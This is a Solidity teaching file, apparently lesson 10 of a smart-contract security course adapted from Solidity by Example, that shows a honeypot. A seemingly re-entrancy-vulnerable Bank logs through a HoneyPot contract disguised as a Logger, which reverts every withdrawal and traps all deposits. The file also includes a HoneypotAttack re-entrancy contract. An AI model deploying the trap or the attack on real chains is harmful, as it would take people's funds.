// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

/**
 * @title Lesson 10 - Honeypot
 * @notice Adapted from Solidity by Example (https://solidity-by-example.org/hacks/honeypot/), MIT.
 *
 * KEY IDEA
 *   A honeypot is bait for hackers. Bank looks re-entrancy vulnerable
 *   (it sends Ether before updating balances), but the `Logger` address
 *   given at deployment is really HoneyPot, which reverts every withdrawal.
 *   Attackers - and honest users - lose whatever they deposit.
 *
 *   This combines two earlier lessons:
 *     - Lesson 01 re-entrancy (the bait)
 *     - Lesson 09 hiding malicious code behind an interface (the trap)
 *
 * LESSON
 *   Read ALL the code a contract calls, including the addresses set at
 *   deployment, before you send money to it.
 */
contract Bank {
    mapping(address => uint256) public balances;
    Logger logger;

    constructor(Logger _logger) {
        logger = Logger(_logger);
    }

    function deposit() public payable {
        balances[msg.sender] += msg.value;
        logger.log(msg.sender, msg.value, "Deposit");
    }

    function withdraw(uint256 _amount) public {
        require(_amount <= balances[msg.sender], "Insufficient funds");

        (bool sent,) = msg.sender.call{value: _amount}(""); // looks exploitable...
        require(sent, "Failed to send Ether");

        balances[msg.sender] -= _amount;
        logger.log(msg.sender, _amount, "Withdraw"); // ...but this always reverts
    }
}

contract Logger {
    event Log(address caller, uint256 amount, string action);

    function log(address _caller, uint256 _amount, string memory _action) public {
        emit Log(_caller, _amount, _action);
    }
}

/// @dev Deployed at the address Bank thinks is a Logger.
contract HoneyPot {
    function log(address, uint256, string memory _action) public pure {
        if (keccak256(bytes(_action)) == keccak256("Withdraw")) {
            revert("It's a trap");
        }
    }
}

contract HoneypotAttack {
    Bank public immutable bank;

    constructor(Bank _bank) {
        bank = _bank;
    }

    receive() external payable {
        if (address(bank).balance >= 1 ether) {
            bank.withdraw(1 ether);
        }
    }

    function attack() public payable {
        bank.deposit{value: 1 ether}();
        bank.withdraw(1 ether);
    }
}
